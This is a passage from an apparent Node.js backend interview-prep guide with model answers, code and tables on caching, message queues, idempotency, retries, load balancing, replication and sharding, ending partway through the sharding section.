\newpage

## 46.5 Area 5: Caching

### Q1. Why and where to cache

**Say this:** "A cache keeps a copy of expensive-to-get data somewhere faster and closer to whoever needs it. That cuts latency, takes load off the database, and saves money. You can cache at every layer: browser, CDN, reverse proxy, app memory, a shared cache like Redis, and the database's own buffer cache. The best cache is the one closest to the user that is still correct. I cache data that is **read often, changes rarely, and is expensive to compute**, and I always decide up front how stale it is allowed to be."

```
User ─▶ Browser cache ─▶ CDN edge ─▶ Load balancer / nginx ─▶ Node app ─▶ Redis ─▶ Database
         (Cache-Control) (s-maxage)    (proxy_cache)          (in-process  (shared  (buffer pool:
         0 ms             ~10 ms                              LRU, ~0.01 ms) ~0.5 ms) hot pages in RAM)
```

| Layer | Good for | Watch out for |
|---|---|---|
| Browser | static assets, user's own GETs | can't purge it; use versioned file names |
| CDN | images, JS/CSS, public pages and APIs (product list) | never cache personalized responses publicly |
| In-process (`lru-cache`) | tiny hot config, feature flags | each instance has its own copy (inconsistent); memory |
| Redis | sessions, query results, rate-limit counters, computed feeds | network hop; invalidation; it's another system to run |
| DB buffer cache | automatic | not a substitute for indexes |

**Numbers to quote:** a Redis GET is about 0.2–1 ms in the same region. A complex Postgres query is 20–500 ms. A 95% hit rate on a 200 ms query moves the average from 200 ms to about 11 ms, and the DB sees 20× less load.

**What NOT to cache:** data that must be exactly current (wallet balance before a debit, stock at checkout), data that is cheap to read anyway, and secrets or PII in shared caches without care.

**Trap:** "Your cache hit rate is 30%. Is caching helping?" Probably not much. Check whether the keys are too specific (per-user and per-page combinations) or the TTL is too short. Measure hit rate, latency and DB load before and after. A cache you never measured is a guess.

**Deep dive:** Ch. 8.1–8.2, Ch. 8.8, Ch. 8.10.

### Q2. Cache-aside vs write-through

**Say this:** "In **cache-aside** (lazy loading), the app checks the cache. On a miss, it reads the DB and fills the cache with a TTL. On a write, it updates the DB and **deletes** the cache key. Only requested data gets cached, and the app keeps working if the cache dies. In **write-through**, every write goes to the cache **and** the DB together, so the cache is always fresh, but writes are slower and you cache data nobody may read. Most Node apps use cache-aside. Write-through suits data that is read immediately after being written."

```js
// CACHE-ASIDE
async function getProduct(id) {
  const key = `product:v1:${id}`;
  const hit = await redis.get(key);
  if (hit) return JSON.parse(hit);                                  // hit
  const product = await Product.findById(id).lean();                // miss -> DB
  if (product) await redis.set(key, JSON.stringify(product), 'EX', 300);
  return product;
}
async function updateProduct(id, changes) {
  const p = await Product.findByIdAndUpdate(id, changes, { new: true }).lean();
  await redis.del(`product:v1:${id}`);                              // invalidate, don't update
  return p;
}

// WRITE-THROUGH
async function updateProductWriteThrough(id, changes) {
  const p = await Product.findByIdAndUpdate(id, changes, { new: true }).lean();   // DB first (source of truth)
  await redis.set(`product:v1:${id}`, JSON.stringify(p), 'EX', 3600);              // then cache, same request
  return p;
}
```

| | Cache-aside | Read-through | Write-through | Write-behind (write-back) |
|---|---|---|---|---|
| Who loads the cache | app, on miss | cache library, on miss | app/cache, on every write | cache, on every write |
| Read after write | miss once, then fresh | same | fresh immediately | fresh immediately |
| Write latency | DB only | DB only | DB + cache | **cache only** (fast) |
| Risk | stale data until TTL/delete; stampede on miss | same | caches unread data | **data loss** if the cache dies before flushing |
| Use for | most reads (default) | when a library/CDN does it | read-heavy data read right after writes (profiles) | counters: views, likes, analytics |

**Trap:** "Why delete the key on write instead of updating it?" Updating has a race. Request A writes the DB (price=100) and request B writes the DB (price=120). If B's cache-set runs before A's, the cache keeps 100 **forever**. Deleting is idempotent: the next read reloads the truth. A small race remains, so keep a TTL as the safety net.

**Deep dive:** Ch. 8.3–8.4.

### Q3. Cache invalidation and TTL

**Say this:** "Invalidation is keeping the cache from serving wrong data after the source changes. I combine three tools. A **TTL** on every key, as the safety net and for bounded staleness. **Explicit deletion on write** for data that must be fresh quickly. And **versioned keys**, or event-driven invalidation for many dependent keys. I pick the TTL from how stale the business can tolerate, and add **jitter** so keys don't all expire at once."

| Strategy | How | When |
|---|---|---|
| TTL only | `SET key val EX 300` | slightly stale is fine (trending products, exchange rates) |
| Delete on write | `DEL product:42` after the DB update | entity caches (product, user profile) |
| Versioned / namespaced keys | `catalog:v17:page:1`; bump `catalog:version` to invalidate all | lists/searches that depend on many rows |
| Event-driven | DB change → event (outbox/CDC) → consumers delete keys | many services caching the same data |
| Tag-based | track keys per tag in a Redis set, delete the set's keys | "everything about seller 9" |

```js
// TTL with jitter: 1000 keys cached at the same moment won't all expire at the same second
const ttl = (base) => base + Math.floor(Math.random() * base * 0.1);
await redis.set(key, value, 'EX', ttl(300));

// Versioned namespace: one INCR invalidates every cached catalog page
const v = (await redis.get('catalog:version')) ?? '1';
const pageKey = `catalog:v${v}:page:${page}`;
// on any product change:
await redis.incr('catalog:version');   // old keys are never read again and expire via their TTL
```

| Data | Reasonable TTL |
|---|---|
| Product detail | 5–15 min + delete on update |
| Home page / trending | 1–5 min |
| User session | sliding, e.g. 30 min idle |
| Config/feature flags | 30–60 s |
| Stock count, wallet balance | don't cache for decisions (read the DB) |

**Trap:** "You delete the cache after updating the DB, and a reader still caches the old value. How?" Reader R misses and reads the old value from the DB. Writer W updates the DB and deletes the key. Then R writes the old value into the cache. Mitigations: short TTLs, a **delayed second delete** (delete again ~1 s later), or version checks (only cache if the row version is ≥ the cached one). Admit that perfect cache consistency is hard. That honesty scores points.

**Deep dive:** Ch. 8.5–8.6.

### Q4. LRU and eviction policies

**Say this:** "When a cache is full, the **eviction policy** decides what to remove. **LRU**, least recently used, removes the item not accessed for the longest time, which is a good default because recent use predicts future use. **LFU** removes the least *frequently* used and is better when some keys are always popular. Others: FIFO, random, and TTL-based. In Redis I set `maxmemory` and a policy like `allkeys-lru` for a pure cache, and `noeviction` for Redis holding queues or sessions."

**Implement an LRU cache in O(1)**, a very common machine-coding question. A JavaScript `Map` remembers insertion order, so it can act as the recency list:

```js
class LRUCache {
  constructor(capacity) {
    this.capacity = capacity;
    this.map = new Map();               // oldest entry first, newest last
  }
  get(key) {
    if (!this.map.has(key)) return undefined;
    const value = this.map.get(key);
    this.map.delete(key);               // move to "most recently used" end
    this.map.set(key, value);
    return value;
  }
  set(key, value) {
    if (this.map.has(key)) this.map.delete(key);
    this.map.set(key, value);
    if (this.map.size > this.capacity) {
      const oldestKey = this.map.keys().next().value;   // first key = least recently used
      this.map.delete(oldestKey);
    }
  }
}

const c = new LRUCache(2);
c.set('a', 1); c.set('b', 2); c.get('a');   // order now: b, a
c.set('c', 3);                              // evicts 'b'
```

*In other languages* (or if asked for the classic design): use a **hash map + doubly linked list**. The map gives O(1) lookup of the list node. The list gives O(1) move-to-front and remove-from-tail.

| Redis `maxmemory-policy` | Evicts | Use for |
|---|---|---|
| `noeviction` | nothing; writes fail when full | queues (BullMQ), sessions, locks: losing them silently is worse |
| `allkeys-lru` | any key, least recently used | pure cache (most common) |
| `allkeys-lfu` | any key, least frequently used | caches with stable hot keys |
| `volatile-lru` / `volatile-lfu` | only keys that have a TTL | mixed: cache keys with TTL + permanent keys |
| `volatile-ttl` | keys closest to expiry | rare |
| `allkeys-random` | random | uniform access |

**Trap:** "Is Redis LRU exact?" No. Redis uses an **approximated LRU**. It samples a few keys (`maxmemory-samples`, default 5) and evicts the oldest among them, which saves memory. Also: **don't put your BullMQ queue and your cache in the same Redis with `allkeys-lru`**, or jobs can be evicted.

**Deep dive:** Ch. 8.7, Ch. 8.10.

### Q5. Cache stampede

**Say this:** "A cache stampede (thundering herd, or dog-piling) happens when a **hot key expires** and thousands of concurrent requests all miss at once and hit the database together, often taking it down. Fixes: let **only one request rebuild** the value (single-flight / a lock) while the others wait or get stale data; **refresh early**, before expiry; serve **stale-while-revalidate**; and add **TTL jitter** so many keys don't expire together."

```js
// 1. In-process single-flight: concurrent misses in ONE Node process share one DB call
const inflight = new Map();
async function getOrLoad(key, ttlSec, loader) {
  const hit = await redis.get(key);
  if (hit) return JSON.parse(hit);
  if (inflight.has(key)) return inflight.get(key);          // join the in-progress load
  const p = (async () => {
    const value = await loader();
    await redis.set(key, JSON.stringify(value), 'EX', ttlSec);
    return value;
  })().finally(() => inflight.delete(key));
  inflight.set(key, p);
  return p;
}

// 2. Across ALL instances: a short Redis lock so only one rebuilds; others serve stale or wait briefly
async function getWithLock(key, ttlSec, loader) {
  const raw = await redis.get(key);
  const entry = raw && JSON.parse(raw);                      // { value, softExpiry }
  if (entry && Date.now() < entry.softExpiry) return entry.value;   // fresh

  const gotLock = await redis.set(`lock:${key}`, '1', 'NX', 'PX', 5000);
  if (gotLock) {
    try {
      const value = await loader();
      // hard TTL is longer than the soft expiry, so stale data stays available during rebuilds
      await redis.set(key, JSON.stringify({ value, softExpiry: Date.now() + ttlSec * 1000 }), 'EX', ttlSec * 3);
      return value;
    } finally { await redis.del(`lock:${key}`); }
  }
  if (entry) return entry.value;                             // someone else is rebuilding: serve stale
  await new Promise((r) => setTimeout(r, 100));              // nothing at all yet: brief wait, then retry
  return getWithLock(key, ttlSec, loader);                   // (cap the retries in real code)
}
```

| Technique | Idea |
|---|---|
| Single-flight / request coalescing | one loader per key; others await the same promise |
| Distributed lock (`SET NX PX`) | one loader across all instances |
| Stale-while-revalidate | serve the old value while one request refreshes |
| Early / probabilistic refresh (XFetch) | randomly refresh *before* expiry, more likely as expiry nears |
| TTL jitter | spread expiries (stops "everything cached at deploy time expires together") |
| Pre-warming | refresh known-hot keys from a cron/job before they expire |

**Trap:** "Related problems?" **Cache penetration**: requests for keys that don't exist (`product:999999999`) always miss and hit the DB. Cache a short-lived "null" result, or use a Bloom filter, and validate IDs. **Cache avalanche**: many keys expire together, or Redis restarts. Use jitter, replicas and DB rate limits.

**Deep dive:** Ch. 8.6.

### Q6. CDN and HTTP caching

**Say this:** "HTTP caching is controlled by response headers. `Cache-Control` says who may cache and for how long. `ETag`/`Last-Modified` let clients **revalidate** cheaply and get a `304 Not Modified` with no body. A CDN is a network of edge servers near users that caches these responses, so most requests never reach my origin. For static assets I use fingerprinted file names with a 1-year `immutable` cache. For APIs, short `s-maxage` on public data and `private`/`no-store` on anything personal."

| `Cache-Control` directive | Meaning |
|---|---|
| `public` | any cache (CDN, proxy, browser) may store it |
| `private` | only the user's browser (personal data) |
| `no-cache` | may store, but **must revalidate** before every use (ETag → 304) |
| `no-store` | never store anywhere (banking pages, tokens, OTP responses) |
| `max-age=N` | fresh for N seconds (browser and shared caches) |
| `s-maxage=N` | overrides max-age for **shared caches** (CDN) only |
| `stale-while-revalidate=N` | serve stale for N s while refreshing in the background |
| `immutable` | will never change; don't even revalidate (fingerprinted assets) |

```
Revalidation with ETag:
1. GET /api/v1/products/42             -> 200, ETag: "v7", Cache-Control: no-cache, body (8 KB)
2. GET /api/v1/products/42             -> client sends If-None-Match: "v7"
   unchanged                           -> 304 Not Modified, no body (saves bandwidth, not the round trip)
   changed                             -> 200, ETag: "v8", new body
```

```js
// Static assets: file names contain a content hash (app.3f9a1c.js), so they can be cached "forever"
app.use('/assets', express.static('dist/assets', { maxAge: '1y', immutable: true }));

// Public API data: CDN caches 60 s, may serve stale for 5 min while refreshing
app.get('/api/v1/products', (req, res) => {
  res.set('Cache-Control', 'public, max-age=0, s-maxage=60, stale-while-revalidate=300');
  res.json(/* ... */);
});

// Personal data: never in a shared cache
app.get('/api/v1/me/orders', requireAuth, (req, res) => {
  res.set('Cache-Control', 'private, no-store');
  res.json(/* ... */);
});
// Express adds a weak ETag to res.send/res.json by default and answers 304 when If-None-Match matches.
```

**CDN essentials:** the **cache key** is usually the URL plus selected headers. Use `Vary` deliberately (e.g. `Vary: Accept-Encoding`). Purge or invalidate on deploys, or better, use versioned URLs. The CDN also gives TLS termination near the user, DDoS absorption and HTTP/3. Useful in India, where users are far from a single Mumbai origin.

**Trap:** "A user saw another user's account page." A personalized response was cached publicly: no `private`/`no-store`, or a CDN rule that caches everything under `/api`, or the cache key ignores the `Cookie`/`Authorization` header. This is **web cache deception/poisoning** territory (Ch. 8.11). Default APIs to `no-store` and opt in to caching.

**Deep dive:** Ch. 8.9, Ch. 8.11.

\newpage

## 46.6 Area 6: Async and Queues

### Q1. Sync vs async, and the event loop

**Say this:** "Synchronous code blocks until it finishes. Asynchronous code starts an operation, keeps going, and handles the result later in a callback or promise. Node runs your JavaScript on **one thread**. Slow I/O (network, disk, DB) is handed to the OS or to **libuv's thread pool**, and the **event loop** runs callbacks when results are ready. That's how one process serves thousands of concurrent connections. The catch: any CPU-heavy synchronous code blocks **everyone**."

```
   ┌───────────────────────────┐
┌─▶│ timers                    │  setTimeout / setInterval callbacks that are due
│  ├───────────────────────────┤
│  │ pending callbacks         │  some deferred system callbacks
│  ├───────────────────────────┤
│  │ poll                      │  wait for I/O, run I/O callbacks (most of your code runs here)
│  ├───────────────────────────┤
│  │ check                     │  setImmediate callbacks
│  ├───────────────────────────┤
└──┤ close callbacks           │  'close' events
   └───────────────────────────┘
   Between EVERY callback: drain process.nextTick queue, then the Promise microtask queue.
   libuv thread pool (default 4 threads): fs, dns.lookup, crypto.pbkdf2/scrypt, zlib.
   Network sockets don't use the pool: they use the OS (epoll/kqueue/IOCP).
```

**Classic output puzzle:**

```js
console.log('A');
setTimeout(() => console.log('B'), 0);
setImmediate(() => console.log('C'));
Promise.resolve().then(() => console.log('D'));
process.nextTick(() => console.log('E'));
console.log('F');
// A F E D, then B and C in EITHER order
```

Why: synchronous code first (A, F), then `nextTick` (E), then promise microtasks (D). From the main module, whether the timer (B) or `setImmediate` (C) runs first depends on how quickly the loop starts. **Inside an I/O callback**, `setImmediate` always runs before a 0 ms timer. Saying "B and C can come in either order" impresses interviewers.

```js
// Blocking vs non-blocking
const data = fs.readFileSync('big.csv');          // ❌ in a request handler: blocks every user
const data2 = await fs.promises.readFile('big.csv'); // ✅ event loop keeps serving others meanwhile
// CPU-heavy work (image resize, bcrypt with high cost, big JSON.parse) -> worker_threads (Q2)
```

**Trap:** "Is Node single-threaded?" Your JavaScript runs on one main thread. Node itself uses more threads: the libuv pool, V8's GC helper threads, and any worker threads you create. And `async` doesn't mean "runs in parallel". An `async` function that does a CPU loop still blocks.

**Deep dive:** Ch. 1, Ch. 36.

### Q2. Concurrency vs parallelism

**Say this:** "**Concurrency** is *dealing with* many tasks at once by interleaving them: one cook juggling several dishes while each one simmers. **Parallelism** is *doing* many tasks at the same instant on multiple CPU cores: several cooks. Node is concurrent by default (the event loop interleaves thousands of I/O waits on one thread). For parallelism you need `worker_threads`, `cluster`/PM2, or multiple containers."

| | Concurrency | Parallelism |
|---|---|---|
| Definition | many tasks *in progress*, interleaved | many tasks *executing* at the same instant |
| Needs multiple cores? | no | yes |
| Helps with | I/O-bound work (DB, HTTP calls) | CPU-bound work (hashing, image/video, compression) |
| In Node | event loop, `Promise.all` | `worker_threads`, `cluster`, PM2, more pods |

```js
// CONCURRENCY: 3 I/O calls overlap their waiting time -> ~max(t1,t2,t3) instead of t1+t2+t3
const [user, orders, wallet] = await Promise.all([getUser(id), getOrders(id), getWallet(id)]);

// PARALLELISM: CPU work on another core so the event loop stays free
const { Worker } = require('node:worker_threads');
function resizeInWorker(buffer) {
  return new Promise((resolve, reject) => {
    const w = new Worker('./resize-worker.js', { workerData: buffer });
    w.once('message', resolve).once('error', reject);
  });
}
// (In production use a pool such as Piscina instead of a new Worker per task.)

// BOUNDED concurrency: don't fire 10,000 requests at once (pool exhaustion, rate limits, memory)
async function mapLimit(items, limit, fn) {
  const results = new Array(items.length);
  let next = 0;
  const workers = Array.from({ length: Math.min(limit, items.length) }, async () => {
    while (next < items.length) {
      const i = next++;                       // safe: JS runs this line without interruption
      results[i] = await fn(items[i], i);
    }
  });
  await Promise.all(workers);
  return results;
}
await mapLimit(userIds, 10, sendReminderEmail);   // at most 10 in flight
```

**Trap:** "Does `Promise.all` run things in parallel?" It runs them **concurrently**. The I/O waits overlap, but the JavaScript callbacks still run one at a time on the main thread. Also, `Promise.all` rejects on the first failure while the others keep running. Use `Promise.allSettled` when you need every result.

**Deep dive:** Ch. 1.4–1.5, Ch. 31.

### Q3. Why use a message queue?

**Say this:** "A message queue lets one service hand off work to another **asynchronously**. The producer puts a message on the queue and moves on, and consumers process it when they can. That gives four things. **Faster responses**: return 202 or 201 without waiting for the email or PDF. **Decoupling**: the order service doesn't need the email service to be up. **Load leveling**: a traffic spike becomes a backlog, not an outage. **Reliability**: retries and dead-letter queues instead of lost work. And I can scale consumers independently."

```
Without a queue (synchronous chain):            With a queue:
POST /orders                                    POST /orders
  ├─ save order        50 ms                       ├─ save order + outbox row (one transaction)  50 ms
  ├─ send email       800 ms  (SMTP slow)          └─ return 201                       total ≈ 50 ms
  ├─ generate invoice 1200 ms                   outbox relay -> queue -> email worker / invoice worker / analytics
  └─ notify analytics 300 ms                    (each retries on its own; a dead email provider doesn't fail orders)
  total ≈ 2.3 s, and fails if ANY step fails
```

```js
// Producer: enqueue and respond (BullMQ on Redis)
const { Queue } = require('bullmq');
const emailQueue = new Queue('emails', { connection });

app.post('/api/v1/orders', async (req, res) => {
  const order = await createOrder(req.user.id, req.body);
  await emailQueue.add('order-confirmation', { orderId: order.id }, { jobId: `order-confirm:${order.id}` }); // jobId dedupes
  res.status(201).json({ data: order });
});

// Consumer: separate process, scaled independently
const { Worker } = require('bullmq');
new Worker('emails', async (job) => {
  const order = await Order.findById(job.data.orderId).lean();   // pass IDs, re-read fresh data
  await mailer.sendOrderConfirmation(order);
}, { connection, concurrency: 20 });
```

**When NOT to use one:** the user needs the result right now (login, a price check), or the extra infrastructure isn't worth it for a small app. A queue adds eventual consistency, monitoring needs and operational cost.

**Trap:** "What if the DB commit succeeds but publishing to the queue fails?" That's the **dual-write problem**. Use the **transactional outbox**: write the event to an `outbox` table in the same DB transaction, and a relay publishes it afterwards.

**Deep dive:** Ch. 9, Ch. 5.8 (outbox), Ch. 19.

### Q4. Queue vs pub/sub

**Say this:** "In a **queue** (point-to-point), each message is processed by **exactly one** of the competing consumers. It distributes *work*, like 'send this email'. In **pub/sub**, each message is delivered to **every subscriber**. It broadcasts *events*, like 'OrderPlaced', and the email, inventory and analytics services each get a copy. Kafka can do both: consumers in the same group share the work like a queue, and separate groups each get every message like pub/sub."

```
QUEUE (work distribution)                 PUB/SUB (event broadcast)
                 ┌─▶ worker 1                               ┌─▶ email service      (gets a copy)
producer ─▶ [ q ]┼─▶ worker 2   each job   publisher ─▶ topic ┼─▶ inventory service  (gets a copy)
                 └─▶ worker 3   ONE worker                  └─▶ analytics service  (gets a copy)
```

| | Queue | Pub/Sub |
|---|---|---|
| Delivery | one consumer per message | every subscriber gets each message |
| Purpose | distribute *commands / work* | broadcast *events / facts* |
| Message after processing | removed | (in a log like Kafka) retained; each group tracks its offset |
| Adding a consumer | more throughput for the same work | a new independent feature |
| Examples | SQS, RabbitMQ queue, BullMQ | SNS, Google Pub/Sub, Redis Pub/Sub, Kafka topics, RabbitMQ fanout exchange |

**Common combination:** **fan-out** with SNS → several SQS queues (one per service). Each service gets its own durable copy and scales its own workers.

**Trap:** "Is Redis Pub/Sub good for order events?" No. Plain Redis Pub/Sub is **fire-and-forget**: a subscriber that is offline or restarting misses messages, with no persistence or replay. Use it for live notifications (Socket.IO across instances). For durable events, use Redis Streams, Kafka or SNS+SQS.

**Deep dive:** Ch. 9.3, Ch. 22.3.

### Q5. At-least-once delivery and idempotency

**Say this:** "There are three delivery guarantees. **At-most-once**: may lose messages, never duplicates. **At-least-once**: never loses, but may deliver **duplicates**. **Exactly-once**: very hard end-to-end across systems. Most real queues (SQS, Kafka by default, BullMQ) are at-least-once. A consumer can crash after doing the work but before acknowledging, so the message comes back. So I make every consumer **idempotent**: processing the same message twice has the same effect as once. That gives 'effectively exactly-once'."

```
Why duplicates happen:
consumer receives msg #81 -> charges / sends email -> CRASH before ack -> visibility timeout ends
-> queue redelivers msg #81 to another consumer -> processed AGAIN
```

```js
// Idempotent consumer: record processed message IDs in the SAME transaction as the side effect
async function handlePaymentCaptured(msg) {
  const client = await pool.connect();
  try {
    await client.query('BEGIN');
    const { rowCount } = await client.query(
      'INSERT INTO processed_messages (message_id) VALUES ($1) ON CONFLICT DO NOTHING', [msg.id]);
    if (rowCount === 0) { await client.query('ROLLBACK'); return; }   // duplicate -> skip, still ack
    await client.query("UPDATE orders SET status = 'paid' WHERE id = $1 AND status = 'pending'", [msg.orderId]);
    await client.query('COMMIT');
  } catch (e) {
    await client.query('ROLLBACK'); throw e;                           // not acked -> redelivered
  } finally { client.release(); }
}
```

Other idempotency techniques:

- **Naturally idempotent operations**: `SET status='paid'` rather than `balance = balance + 100`.
- **Unique constraints**: one invoice per `order_id`.
- **Conditional updates**: `WHERE status = 'pending'`.
- **Idempotency keys sent to external APIs**: Stripe and Razorpay accept them, so a retried charge isn't charged twice.

**Trap:** "Kafka has exactly-once semantics, so I don't need idempotency?" Kafka's EOS covers *read from Kafka → process → write to Kafka* transactions. The moment your consumer writes to Postgres or sends an email, you're back to at-least-once, and **you** need idempotency.

**Deep dive:** Ch. 9.4, Ch. 6.6, Ch. 20.2 (webhooks are at-least-once too).

### Q6. Retries and dead letter queues

**Say this:** "When processing fails, I retry **only transient errors** (timeouts, 503s, deadlocks) with **exponential backoff plus jitter**, up to a maximum number of attempts. Permanent errors (validation failure, 'order not found') shouldn't be retried at all. When a message exhausts its retries, it goes to a **dead letter queue**. The DLQ stops one bad 'poison' message from blocking or burning the system, keeps it for inspection, and lets me alert on it and **redrive** it after a fix."

```js
// BullMQ: retries with exponential backoff, and a DLQ for exhausted jobs
const { Queue, Worker, UnrecoverableError } = require('bullmq');
const invoices = new Queue('invoices', { connection });
const invoicesDLQ = new Queue('invoices-dlq', { connection });

await invoices.add('generate', { orderId }, {
  attempts: 5,
  backoff: { type: 'exponential', delay: 2000 },   // 2s, 4s, 8s, 16s between attempts
  removeOnComplete: 1000,                          // keep the last 1000 for debugging
  removeOnFail: false,
});

const worker = new Worker('invoices', async (job) => {
  const order = await Order.findById(job.data.orderId).lean();
  if (!order) throw new UnrecoverableError('ORDER_NOT_FOUND');   // permanent: fail now, no retries
  await generateInvoicePdf(order);                               // transient errors throw -> retried
}, { connection });

worker.on('failed', async (job, err) => {
  if (!job) return;
  const exhausted = err instanceof UnrecoverableError || job.attemptsMade >= (job.opts.attempts ?? 1);
  if (exhausted) {
    await invoicesDLQ.add('dead', { original: job.data, error: err.message, failedAt: Date.now() });
    logger.error({ jobId: job.id, err }, 'invoice job moved to DLQ');   // + alert on DLQ depth > 0
  }
});
```

AWS SQS configures the DLQ on the source queue as a "redrive policy":

```json
{ "deadLetterTargetArn": "arn:aws:sqs:ap-south-1:123456789012:invoices-dlq", "maxReceiveCount": "5" }
```

| Retry rule | Why |
|---|---|
| Retry only transient errors | retrying a validation error 5 times just wastes 5× the work |
| Exponential backoff + **jitter** | gives the dependency time to recover; jitter stops all retries arriving in sync |
| Cap attempts and total time | infinite retries hide bugs and pile up load |
| Idempotent handlers | a retry must not double-charge (Q5) |
| Alert on DLQ depth | a silent DLQ is a black hole of lost orders |
| Redrive tooling | after fixing the bug, move DLQ messages back to the main queue |

**Trap:** "Retries at every layer: client, gateway, service, DB driver, each trying 3 times?" That's **retry amplification**: 3 × 3 × 3 = 27 attempts per user click, which turns a slow dependency into a dead one. Retry at **one** layer, use retry budgets, and pair retries with circuit breakers (Area 7, Q6).

**Deep dive:** Ch. 9.7, Ch. 13.3–13.5.

\newpage

## 46.7 Area 7: Scaling, Reliability

### Q1. Vertical vs horizontal scaling

**Say this:** "**Vertical scaling** (scale up) means a bigger machine: more CPU and RAM. It's simple, needs no code changes, and works well for databases, but it has a hard ceiling, gets expensive, and is a single point of failure. **Horizontal scaling** (scale out) means more machines behind a load balancer. There's no real ceiling, you get redundancy, and you can autoscale, but the app must be **stateless** and you inherit distributed-system problems. I scale API servers horizontally, and scale the database vertically first, then add read replicas, and shard only as a last resort."

| | Vertical (up) | Horizontal (out) |
|---|---|---|
| How | bigger instance (4 → 32 vCPU) | more instances behind an LB |
| Code changes | none | must be stateless: sessions/cache/uploads go to Redis/S3 |
| Limit | the biggest machine available | practically none |
| Failure | single point of failure | one instance dies, others serve |
| Downtime to scale | often a restart | none (add instances) |
| Cost curve | steep at the top end | roughly linear |
| Typical use | databases, early-stage apps | stateless APIs, workers |

**What "stateless" requires in Node:** no in-memory sessions (use Redis), no uploads on local disk (use S3), no in-memory rate-limit counters or caches that must be shared (use Redis), no in-process cron that would run on every instance (use a scheduler or a lock). Also note that **one Node process uses one core** for JavaScript. Scaling a 16-core machine "vertically" only helps if you run multiple processes (cluster/PM2) or containers.

**Trap:** "Traffic doubled and you added servers, but latency didn't improve. Why?" The bottleneck is elsewhere: usually the **database** (more app servers means more connections and more queries), a shared Redis, or an external API. Find the bottleneck with metrics and traces before scaling anything.

**Deep dive:** Ch. 23.1–23.2, Ch. 31, Ch. 37.16 (scaling ladder).

### Q2. Load balancing

**Say this:** "A load balancer spreads incoming requests across healthy servers, using **health checks** to stop sending traffic to dead or not-ready ones. That gives scalability and availability. An **L4** balancer works on TCP/UDP connections and is fast and content-blind. An **L7** balancer understands HTTP, so it can route by path, host or header, terminate TLS, and retry. Common algorithms: round robin, weighted, least connections, and IP-hash or consistent hashing for affinity."

| Algorithm | How | Good for |
|---|---|---|
| Round robin | 1, 2, 3, 1, 2, 3 ... | identical servers, similar request cost |
| Weighted round robin | bigger servers get more | mixed instance sizes, canary (5% to new version) |
| **Least connections** | send to the server with the fewest active connections | uneven request durations (some slow endpoints) |
| Least response time | fastest + least busy | latency-sensitive services |
| IP hash / consistent hashing | same client/key → same server | caches per node, WebSocket affinity |
| Random of two (P2C) | pick 2 at random, send to the less loaded | large fleets; simple and robust |

```nginx
upstream api {
  least_conn;
  server 10.0.1.11:3000 max_fails=3 fail_timeout=30s;   # passive health checking
  server 10.0.1.12:3000 max_fails=3 fail_timeout=30s;
  server 10.0.1.13:3000 backup;                          # only used if the others are down
  keepalive 64;                                          # reuse upstream connections
}
server {
  listen 443 ssl http2;                                  # TLS terminates here
  location /api/ {
    proxy_pass http://api;
    proxy_http_version 1.1;
    proxy_set_header Connection "";
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
    proxy_set_header X-Forwarded-Proto $scheme;
    proxy_read_timeout 30s;
  }
}
```

**Health checks:** the LB polls `/health/ready`. **Readiness** asks "can I serve traffic? Are the DB and Redis reachable?" **Liveness** asks "is the process stuck? If so, restart it". During deploys, mark the instance not-ready first, then drain connections (graceful shutdown, Ch. 24).

**Managed options:** AWS ALB (L7) and NLB (L4), GCP Load Balancing, Cloudflare. nginx/HAProxy/Envoy if you run your own. In Kubernetes, a Service (L4) plus an Ingress or Gateway (L7).

**Trap:** "Sticky sessions: good idea?" They're a workaround for stateful servers. Traffic becomes uneven, and the user's session dies with their server. Prefer stateless servers with sessions in Redis. Use affinity only where unavoidable, such as Socket.IO's HTTP long-polling fallback.

**Deep dive:** Ch. 23.3, Ch. 24.2, Ch. 22.3.

### Q3. Replication and read replicas

**Say this:** "Replication keeps copies of the database on several servers. In the common **leader–follower** setup, all writes go to the primary, which streams its log (WAL/oplog) to replicas. Replicas give **high availability** (promote one if the primary dies) and **read scaling** (send reads to replicas). The catch is **replication lag**: async replicas can be milliseconds to seconds behind, so a user may not see their own write. I route reads that need fresh data to the primary."

| | Synchronous replication | Asynchronous replication |
|---|---|---|
| Commit waits for | at least one replica to confirm | only the primary |
| Data loss on primary crash | none (for acknowledged writes) | recent writes may be lost |
| Write latency | higher | lower |
| Typical | one sync standby + others async; Mongo `w: 'majority'` | default for most read replicas |

```js
// Two pools: writes and fresh reads -> primary, tolerant reads -> replica
const primary = new Pool({ connectionString: process.env.DB_PRIMARY_URL });
const replica = new Pool({ connectionString: process.env.DB_REPLICA_URL });

// Read-your-own-writes: after a user writes, read their data from the primary for a few seconds
async function getMyOrders(userId) {
  const recentlyWrote = await redis.exists(`wrote:${userId}`);   // set with EX 5 on every write by this user
  const db = recentlyWrote ? primary : replica;
  return (await db.query('SELECT * FROM orders WHERE user_id = $1 ORDER BY created_at DESC LIMIT 20', [userId])).rows;
}
// MongoDB: readPreference 'primary' (default) vs 'secondaryPreferred'; use causally consistent sessions for read-your-writes.
```

**Lag problems to name:**

- **Read-your-writes**: "I placed an order but my order list is empty."
- **Monotonic reads**: refresh twice, and the second read hits a more-lagged replica, so data goes backwards.
- **Stale reads used for decisions**: never check stock or balance on a replica before writing.

**Failover:** detect the primary failure, promote the most up-to-date replica, repoint clients (via DNS or a proxy), and prevent the old primary from coming back as a second leader (**split brain**). Managed databases (RDS, Atlas) automate this. Your app still needs retries for the few seconds of failover.

**Trap:** "Are replicas backups?" No. A `DELETE FROM orders` without a WHERE clause is replicated faithfully to every replica within milliseconds. You still need backups with point-in-time recovery.

**Deep dive:** Ch. 23.4, Ch. 37.13, Ch. 37.17.

### Q4. Database sharding

**Say this:** "Sharding splits one big dataset across **multiple database servers**, each holding a subset of rows, chosen by a **shard key**. It scales **writes** and storage beyond one machine, which replicas can't do. Everything depends on the shard key. It should spread data and load evenly, and most queries should include it, so they hit one shard instead of all of them. It's the last step on the scaling ladder, after indexing, caching, vertical scaling, read replicas and partitioning, because it makes joins, transactions and operations much harder."

| Strategy | How | Pros / cons |
|---|---|---|
| Range | `user_id 1–1M → shard A, 1M–2M → B` | range scans are easy; **hot spots** (all new users land on the last shard) |
| Hash | `hash(user_id) % N` / consistent hashing | even spread; range queries hit all shards; resharding is hard with plain `% N` |
| Directory / lookup | a table maps `tenant → shard` | flexible (move a big tenant alone); the lookup service is critical |
| Geo | `region = IN → Mumbai shard` | data residency (DPDP), latency; uneven sizes |

```
Choosing a shard key for orders:
  ✅ user_id   -> "my orders" hits one shard, writes spread across users
  ❌ created_at -> every new order goes to the newest shard (hot spot)
